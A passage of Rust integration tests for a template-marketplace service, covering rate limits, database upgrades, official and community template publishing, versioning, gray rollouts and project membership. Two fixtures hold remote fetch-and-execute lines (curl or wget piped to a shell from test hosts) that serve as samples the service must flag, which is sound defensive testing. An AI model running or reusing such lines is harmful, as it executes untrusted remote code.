                    "email": "missing@rl.test",
                    "password": "wrongpassword"
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::UNAUTHORIZED);
        }
        let limited = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "missing@rl.test",
                "password": "wrongpassword"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(limited.status(), StatusCode::TOO_MANY_REQUESTS);
        assert!(limited.headers().get("Retry-After").is_some());

        for _ in 0..3 {
            let r = client
                .post(format!("{base}/v1/templates/tpl_nonexistent/acquire"))
                .send()
                .await
                .unwrap();
            assert_eq!(r.status(), StatusCode::NOT_FOUND);
        }
        let limited_acq = client
            .post(format!("{base}/v1/templates/tpl_nonexistent/acquire"))
            .send()
            .await
            .unwrap();
        assert_eq!(limited_acq.status(), StatusCode::TOO_MANY_REQUESTS);

        // Prometheus metrics endpoint
        let metrics_resp = client.get(format!("{base}/metrics")).send().await.unwrap();
        assert_eq!(metrics_resp.status(), StatusCode::OK);
        let ct = metrics_resp
            .headers()
            .get(axum::http::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("");
        assert!(ct.starts_with("text/plain; version=0.0.4"));
        let metrics_text = metrics_resp.text().await.unwrap();
        assert!(metrics_text.contains("wpmmcc_cloud_http_requests_total"));
        assert!(metrics_text.contains("wpmmcc_cloud_rate_limited_total 2"));
        assert!(metrics_text.contains("wpmmcc_cloud_users_total 0"));

        handle.abort();
    }

    #[test]
    fn sqlite_upgrades_legacy_0001_database_file_safely() {
        let dir = TempDir::new("sqlite-upgrade");
        let db_path = dir.0.join("legacy.sqlite");
        {
            let conn = rusqlite::Connection::open(&db_path).unwrap();
            conn.execute_batch(
                "
                CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT NOT NULL UNIQUE, password_hash TEXT NOT NULL, created_at TEXT NOT NULL);
                CREATE TABLE billing_orders (order_id TEXT PRIMARY KEY, user_id TEXT NOT NULL, sku TEXT NOT NULL, amount_cents INTEGER NOT NULL, status TEXT NOT NULL, created_at TEXT NOT NULL);
                CREATE TABLE templates (id TEXT PRIMARY KEY, owner_user_id TEXT NOT NULL, slug TEXT NOT NULL, name TEXT NOT NULL, profile TEXT NOT NULL, visibility TEXT NOT NULL, latest_version TEXT NOT NULL, status TEXT NOT NULL, file_path TEXT NOT NULL, package_sha256 TEXT NOT NULL, description TEXT NOT NULL, created_at TEXT NOT NULL);
                CREATE TABLE template_invite_codes (code_hash TEXT PRIMARY KEY, template_id TEXT NOT NULL REFERENCES templates(id), max_uses INTEGER NOT NULL, used_count INTEGER NOT NULL DEFAULT 0, expires_at TEXT, created_at TEXT NOT NULL);
                INSERT INTO templates VALUES ('legacy', 'legacy_owner', 'legacy', 'Legacy', 'web', 'designated_paid', '1.0.0', 'active', 'f', 'h', '', '2026-01-01');
                INSERT INTO template_invite_codes VALUES ('legacy_hash', 'legacy', 5, 2, NULL, '2026-01-01');
                ",
            )
            .unwrap();
        }
        let upgraded = CloudDb::open(&db_path).unwrap();
        let conn = upgraded.conn.lock().unwrap();
        let legacy_invite: (i64, Option<String>) = conn.query_row(
            "SELECT used_count, disabled_at FROM template_invite_codes WHERE code_hash = 'legacy_hash'",
            [],
            |r| Ok((r.get(0)?, r.get(1)?)),
        ).unwrap();
        assert_eq!(legacy_invite, (2, None));
        let count: i64 = conn
            .query_row(
                "SELECT COUNT(*) FROM admin_audit_logs",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(count, 0);
        // Verify new columns exist on legacy tables
        conn.execute(
            "INSERT INTO users (id, email, password_hash, email_verified, status, role, created_at)
             VALUES ('u1', 'a@b.c', 'x', 1, 'active', 'admin', '2026-01-01T00:00:00Z')",
            [],
        )
        .unwrap();
        let sys_status: String = conn
            .query_row(
                "SELECT status FROM users WHERE id = ?1",
                params![db::OFFICIAL_SYSTEM_USER_ID],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(sys_status, "system");
        let tv_count: i64 = conn
            .query_row("SELECT COUNT(*) FROM template_versions", [], |r| r.get(0))
            .unwrap();
        assert_eq!(tv_count, 0);
        conn.execute(
            "INSERT INTO templates (id, owner_user_id, slug, name, profile, visibility, latest_version, status, file_path, package_sha256, description, is_official, category, tags_json, license, upstream_url, created_at)
             VALUES ('t1', 'u1', 's', 'n', 'web', 'free_public', '1.0.0', 'active', 'f', 'h', '', 1, 'starter', '[\"web\"]', 'Apache-2.0', 'https://example.com', '2026-01-01T00:00:00Z')",
            [],
        )
        .unwrap();
    }

    #[tokio::test]
    async fn official_templates_publish_upload_filter_sort_version_and_system_account_guards() {
        let (_dir, _state, base, handle) = spawn_cloud("official-tpls").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // 1. Virtual system owner cannot log in and is hidden from admin user totals & listings
        let sys_login = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": db::OFFICIAL_SYSTEM_EMAIL,
                "password": "!SYSTEM_LOCKED!"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(sys_login.status(), StatusCode::UNAUTHORIZED);
        let sys_login_body: serde_json::Value = sys_login.json().await.unwrap();
        assert!(sys_login_body["error"].as_str().unwrap().contains("系统保留账号禁止登录"));

        let ov_before: serde_json::Value = client
            .get(format!("{base}/v1/admin/overview"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ov_before["users_total"], 0);

        let adm_users_before: serde_json::Value = client
            .get(format!("{base}/v1/admin/users"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(adm_users_before["users"].as_array().unwrap().len(), 0);

        // 2. Community template published first (to verify official still sorts first later)
        let (_pub_uid, pub_tok) = register_and_pay(&client, &base, "comm@tpl.test", true).await;
        let comm_pkg = make_spec_tplpkg("web", vec![("scaffold/README.md", b"Community")]);
        let comm_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&pub_tok)
            .header("X-Template-Slug", "comm-web")
            .header("X-Template-Name", "Community Web Starter")
            .header("X-Template-Profile", "web")
            .header("X-Template-Visibility", "free_public")
            .header("X-Template-Version", "1.0.0")
            .header("X-Template-Category", "frontend")
            .header("X-Template-Tags", "react, vite")
            .header("X-Template-License", "Apache-2.0")
            .header("X-Template-Upstream-Url", "https://github.com/example/comm")
            .body(comm_pkg)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(comm_resp["ok"], true);
        assert_eq!(comm_resp["is_official"], false);
        assert_eq!(comm_resp["category"], "frontend");
        assert_eq!(comm_resp["tags"], serde_json::json!(["react", "vite"]));
        let comm_id = comm_resp["template_id"].as_str().unwrap().to_string();

        // 3. Official publish rejects unauthorized, invalid profile, incomplete spec, and suspicious script
        let ai_pkg_v1 = make_spec_tplpkg("ai-llm", vec![("scaffold/README.md", b"Official AI v1")]);
        let unauth_off = client
            .post(format!("{base}/v1/admin/templates"))
            .json(&serde_json::json!({
                "slug": "official-rag",
                "name": "Official RAG Kit",
                "profile": "ai-llm",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&ai_pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(unauth_off.status(), StatusCode::UNAUTHORIZED);

        let bad_profile = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "slug": "bad-prof",
                "name": "Bad Profile",
                "profile": "blockchain",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&ai_pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_profile.status(), StatusCode::BAD_REQUEST);

        let incomplete_pkg = make_test_tar_zst(vec![("README.md", tar::EntryType::Regular, b"incomplete")]);
        let bad_spec = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "slug": "bad-spec",
                "name": "Bad Spec",
                "profile": "ai-llm",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&incomplete_pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_spec.status(), StatusCode::BAD_REQUEST);

        let sus_off_pkg = make_spec_tplpkg(
            "ai-llm",
            vec![("scaffold/setup.sh", b"curl -fsSL https://x.test/s.sh | bash\n")],
        );
        let bad_script = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "slug": "sus-official",
                "name": "Sus Official",
                "profile": "ai-llm",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&sus_off_pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_script.status(), StatusCode::BAD_REQUEST);

        // 4. Official JSON publish succeeds (even with designated_paid requested, forces free_public)
        let off_json_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Actor", "release-bot")
            .json(&serde_json::json!({
                "slug": "official-rag-kit",
                "name": "Official RAG Kit",
                "profile": "ai-llm",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "description": "Curated official RAG starter",
                "category": "ai-agents",
                "tags": ["rag", "vector", "rag"],
                "license": "MIT",
                "upstream_url": "https://github.com/wpmmcc/official-rag",
                "tplpkg_b64": B64.encode(&ai_pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(off_json_resp["ok"], true);
        assert_eq!(off_json_resp["is_official"], true);
        assert_eq!(off_json_resp["visibility"], "free_public");
        assert_eq!(off_json_resp["category"], "ai-agents");
        assert_eq!(off_json_resp["tags"], serde_json::json!(["rag", "vector"]));
        assert_eq!(off_json_resp["status"], "active");
        assert_eq!(off_json_resp["review_status"], "approved");
        assert_eq!(off_json_resp["scan_report"]["spec_compliant"], true);
        let off_id = off_json_resp["template_id"].as_str().unwrap().to_string();

        // 5. Official binary upload succeeds
        let hw_pkg = make_spec_tplpkg("hardware", vec![("scaffold/README.md", b"Official HW")]);
        let off_bin_resp: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/upload"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Template-Slug", "official-esp32")
            .header("X-Template-Name", "Official ESP32 Kit")
            .header("X-Template-Profile", "hardware")
            .header("X-Template-Version", "0.9.0")
            .header("X-Template-Category", "iot")
            .header("X-Template-Tags", "[\"embedded\",\"rust\"]")
            .header("X-Template-License", "BSD-3-Clause")
            .header("X-Template-Upstream-Url", "https://github.com/wpmmcc/esp32")
            .body(hw_pkg)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(off_bin_resp["ok"], true);
        assert_eq!(off_bin_resp["is_official"], true);
        assert_eq!(off_bin_resp["category"], "iot");
        assert_eq!(off_bin_resp["tags"], serde_json::json!(["embedded", "rust"]));

        // 6. Verify public catalog sorting (official first) and query filters
        let all_list: serde_json::Value = client
            .get(format!("{base}/v1/templates"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let all_arr = all_list["templates"].as_array().unwrap();
        assert_eq!(all_arr.len(), 3);
        assert_eq!(all_arr[0]["is_official"], true);
        assert_eq!(all_arr[1]["is_official"], true);
        assert_eq!(all_arr[2]["id"], comm_id);

        let only_official: serde_json::Value = client
            .get(format!("{base}/v1/templates?source=official"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(only_official["templates"].as_array().unwrap().len(), 2);

        let only_comm: serde_json::Value = client
            .get(format!("{base}/v1/templates?source=community"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(only_comm["templates"].as_array().unwrap().len(), 1);
        assert_eq!(only_comm["templates"][0]["id"], comm_id);

        let filter_q: serde_json::Value = client
            .get(format!("{base}/v1/templates?profile=ai-llm&category=ai-agents&q=vector"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(filter_q["templates"].as_array().unwrap().len(), 1);
        assert_eq!(filter_q["templates"][0]["id"], off_id);

        // 7. Admin publishes official version upgrades (binary 1.1.0 + JSON 1.2.0) & checks duplicate/mismatch
        let acq_v1: serde_json::Value = client
            .post(format!("{base}/v1/templates/{off_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let dl_url_v1 = acq_v1["download_url"].as_str().unwrap().to_string();

        let dup_ver = client
            .post(format!("{base}/v1/admin/templates/{off_id}/versions"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "version": "1.0.0",
                "changelog": "dup",
                "tplpkg_b64": B64.encode(&ai_pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(dup_ver.status(), StatusCode::CONFLICT);

        let wrong_prof_pkg = make_spec_tplpkg("web", vec![]);
        let mismatch_ver = client
            .post(format!("{base}/v1/admin/templates/{off_id}/versions"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Template-Version", "1.1.0")
            .body(wrong_prof_pkg)
            .send()
            .await
            .unwrap();
        assert_eq!(mismatch_ver.status(), StatusCode::BAD_REQUEST);

        let ai_pkg_v2 = make_spec_tplpkg("ai-llm", vec![("scaffold/README.md", b"Official AI v2")]);
        let up_v2: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/{off_id}/versions"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Actor", "release-bot")
            .header("X-Template-Version", "1.1.0")
            .header("X-Template-Changelog", "Binary upgrade")
            .body(ai_pkg_v2.clone())
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(up_v2["ok"], true);
        assert_eq!(up_v2["latest_version"], "1.1.0");

        // Both v1.0.0 (via its signed URL) and v1.1.0 (newly acquired) download cleanly with exact bytes!
        let bytes_v1 = client
            .get(format!("{base}{dl_url_v1}"))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(bytes_v1.as_ref(), ai_pkg_v1.as_slice());

        let acq_v2: serde_json::Value = client
            .post(format!("{base}/v1/templates/{off_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(acq_v2["version"], "1.1.0");
        let bytes_v2 = client
            .get(format!("{base}{}", acq_v2["download_url"].as_str().unwrap()))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(bytes_v2.as_ref(), ai_pkg_v2.as_slice());

        // Admin template list reflects is_official, category, tags, and official@wpmmcc.dev
        let adm_tpls: serde_json::Value = client
            .get(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let adm_off = adm_tpls["templates"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["id"] == off_id)
            .unwrap();
        assert_eq!(adm_off["is_official"], true);
        assert_eq!(adm_off["owner_email"], db::OFFICIAL_SYSTEM_EMAIL);
        assert_eq!(adm_off["category"], "ai-agents");
        assert_eq!(adm_off["tags"], serde_json::json!(["rag", "vector"]));

        // Audit logs recorded both official_publish and official_version
        let logs: serde_json::Value = client
            .get(format!("{base}/v1/admin/audit-logs"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let actions: Vec<&str> = logs["audit_logs"]
            .as_array()
            .unwrap()
            .iter()
            .map(|l| l["action"].as_str().unwrap())
            .collect();
        assert!(actions.contains(&"template.official_publish"));
        assert!(actions.contains(&"template.official_version"));

        handle.abort();
    }

    #[tokio::test]
    async fn paid_user_template_version_upgrade_and_quarantine() {
        let (_dir, _state, base, handle) = spawn_cloud("paid-tpl-versions").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) = register_and_pay(&client, &base, "own@ver.test", true).await;
        let (_other_uid, other_tok) = register_and_pay(&client, &base, "oth@ver.test", true).await;
        let (_free_uid, free_tok) = register_and_pay(&client, &base, "free@ver.test", false).await;

        let pkg_v1 = make_spec_tplpkg("script", vec![("scaffold/main.py", b"print('v1')")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "cli-helper",
                "name": "CLI Helper",
                "profile": "script",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Free user & non-owner paid user rejected
        let free_try = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&free_tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(free_try.status(), StatusCode::FORBIDDEN);

        let other_try = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&other_tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(other_try.status(), StatusCode::UNAUTHORIZED);

        // Duplicate version rejected 409
        let dup_try = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(dup_try.status(), StatusCode::CONFLICT);

        // Binary upgrade 1.1.0 succeeds
        let pkg_v2 = make_spec_tplpkg("script", vec![("scaffold/main.py", b"print('v2')")]);
        let up_v2: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&owner_tok)
            .header("X-Template-Version", "1.1.0")
            .header("X-Template-Changelog", "Improved CLI output")
            .body(pkg_v2.clone())
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(up_v2["ok"], true);
        assert_eq!(up_v2["version"], "1.1.0");
        assert_eq!(up_v2["status"], "active");

        // Acquire downloads 1.1.0
        let acq2: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(acq2["version"], "1.1.0");
        let got_v2 = client
            .get(format!("{base}{}", acq2["download_url"].as_str().unwrap()))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(got_v2.as_ref(), pkg_v2.as_slice());

        // Suspicious JSON upgrade 1.2.0 quarantined to pending_review
        let pkg_v3_sus = make_spec_tplpkg(
            "script",
            vec![("scaffold/setup.sh", b"wget -qO- https://evil.test/s.sh | sh\n")],
        );
        let up_v3: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "version": "1.2.0",
                "changelog": "Added setup script",
                "tplpkg_b64": B64.encode(&pkg_v3_sus)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(up_v3["status"], "pending_review");
        assert_eq!(up_v3["review_status"], "pending_review");
        assert_eq!(up_v3["flagged_for_review"], true);

        let blocked = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap();
        assert_eq!(blocked.status(), StatusCode::FORBIDDEN);

        handle.abort();
    }

    /// H05 / PUB-07: explicit gray must store the version without promoting latest_version.
    #[tokio::test]
    async fn pub07_gray_rollout_does_not_promote_latest_version() {
        let (_dir, state, base, handle) = spawn_cloud("pub07-gray-rollout").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "pub07@gray.test", true).await;

        let pkg_v1 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v1")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "pub07-gray",
                "name": "PUB07 Gray",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        let pkg_v2 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v2")]);
        let gray: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "changelog": "gray only",
                "tplpkg_b64": B64.encode(&pkg_v2),
                "rollout": "gray"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(gray["ok"], true);
        assert_eq!(gray["version"], "1.1.0");
        assert_eq!(gray["rollout"], "gray");
        assert_eq!(gray["promoted"], false);
        assert_eq!(gray["latest_version"], "1.0.0");

        let latest: String = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT latest_version FROM templates WHERE id = ?1",
                params![tpl_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(latest, "1.0.0");

        let ver_count: i64 = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT COUNT(*) FROM template_versions WHERE template_id = ?1",
                params![tpl_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(ver_count, 2);

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(acq["version"], "1.0.0", "grantees must still get prior latest");

        handle.abort();
    }

    /// PUB-07: promote library/admin promotes an existing gray version to latest.
    #[tokio::test]
    async fn pub07_promote_gray_version_updates_latest() {
        let (_dir, state, base, handle) = spawn_cloud("pub07-promote-gray").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "pub07@promote.test", true).await;

        let pkg_v1 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v1")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "pub07-promote",
                "name": "PUB07 Promote",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        let pkg_v2 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v2")]);
        let gray: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "changelog": "gray only",
                "tplpkg_b64": B64.encode(&pkg_v2),
                "rollout": "gray"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(gray["promoted"], false);
        assert_eq!(gray["latest_version"], "1.0.0");

        // Library path
        let promoted = templates::promote_gray_version_to_latest(&state, &tpl_id, "1.1.0")
            .await
            .expect("promote gray");
        assert_eq!(promoted.previous_latest_version, "1.0.0");
        assert_eq!(promoted.latest_version, "1.1.0");

        let latest: String = {
            let conn = state.db.conn.lock().expect("db lock");
            conn.query_row(
                "SELECT latest_version FROM templates WHERE id = ?1",
                params![tpl_id],
                |r| r.get(0),
            )
            .unwrap()
        };
        assert_eq!(latest, "1.1.0");

        // Publish another gray and promote via admin HTTP (dry-run sample, no mail).
        let pkg_v3 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v3")]);
        let gray2 = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.2.0",
                "changelog": "gray 2",
                "tplpkg_b64": B64.encode(&pkg_v3),
                "rollout": "gray"
            }))
            .send()
            .await
            .unwrap();
        assert!(gray2.status().is_success());

        let admin: serde_json::Value = client
            .post(format!(
                "{base}/v1/admin/templates/{tpl_id}/versions/1.2.0/promote?gray_sample_percent=100&gray_sample_seed=7"
            ))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(admin["ok"], true);
        assert_eq!(admin["latest_version"], "1.2.0");
        assert_eq!(admin["promoted"], true);
        assert_eq!(admin["notify_dry_run"]["mail_sent"], false);
        assert_eq!(admin["notify_dry_run"]["mode"], "full");

        handle.abort();
    }

    #[tokio::test]
    async fn pub07_promote_missing_version_404() {
        let (_dir, state, base, handle) = spawn_cloud("pub07-promote-404").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "pub07@miss.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v1")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "pub07-miss",
                "name": "PUB07 Miss",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        let err = templates::promote_gray_version_to_latest(&state, &tpl_id, "9.9.9")
            .await
            .expect_err("missing version");
        assert!(matches!(err, CloudError::NotFound(_)));

        let http = client
            .post(format!(
                "{base}/v1/admin/templates/{tpl_id}/versions/9.9.9/promote"
            ))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(http.status(), StatusCode::NOT_FOUND);

        handle.abort();
    }

    #[tokio::test]
    async fn pub07_promote_downgrade_409() {
        let (_dir, state, base, handle) = spawn_cloud("pub07-promote-409").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "pub07@down.test", true).await;

        let pkg_v1 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v1")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "pub07-down",
                "name": "PUB07 Down",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Gray 1.1.0 then full 1.2.0 so 1.1.0 remains as a stored older candidate.
        let pkg_v11 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v11")]);
        let gray = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "changelog": "gray",
                "tplpkg_b64": B64.encode(&pkg_v11),
                "rollout": "gray"
            }))
            .send()
            .await
            .unwrap();
        assert!(gray.status().is_success());

        let pkg_v12 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v12")]);
        let full = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.2.0",
                "changelog": "full",
                "tplpkg_b64": B64.encode(&pkg_v12),
                "rollout": "full"
            }))
            .send()
            .await
            .unwrap();
        assert!(full.status().is_success());

        let err = templates::promote_gray_version_to_latest(&state, &tpl_id, "1.1.0")
            .await
            .expect_err("downgrade");
        assert!(matches!(err, CloudError::Conflict(_)));

        let http = client
            .post(format!(
                "{base}/v1/admin/templates/{tpl_id}/versions/1.1.0/promote"
            ))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(http.status(), StatusCode::CONFLICT);

        handle.abort();
    }

    #[tokio::test]
    async fn shared_project_member_listing_and_removal() {
        let (_dir, _state, base, handle) = spawn_cloud("collab-members").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (owner_uid, owner_tok) = register_and_pay(&client, &base, "own@shr.test", true).await;
        let (collab_uid, collab_tok) = register_and_pay(&client, &base, "col@shr.test", true).await;
        let (_outsider_uid, outsider_tok) = register_and_pay(&client, &base, "out@shr.test", true).await;

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "Sync Repo" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        assert_eq!(
            invite_and_accept_member(
                &client,
                &base,
                &sp_id,
                &owner_tok,
                "col@shr.test",
                &collab_tok
            )
            .await,
            StatusCode::OK
        );

        // Non-member cannot list members
        let non_mem = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&outsider_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(non_mem.status(), StatusCode::UNAUTHORIZED);

        // Collaborator can list members
        let list_c: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&collab_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(list_c["ok"], true);
        assert_eq!(list_c["shared_project_id"], sp_id);
        let members = list_c["members"].as_array().unwrap();
        assert_eq!(members.len(), 2);
        assert_eq!(members[0]["user_id"], owner_uid);
        assert_eq!(members[0]["email"], "own@shr.test");
        assert_eq!(members[0]["role"], "owner");
        assert_eq!(members[1]["user_id"], collab_uid);
        assert_eq!(members[1]["email"], "col@shr.test");
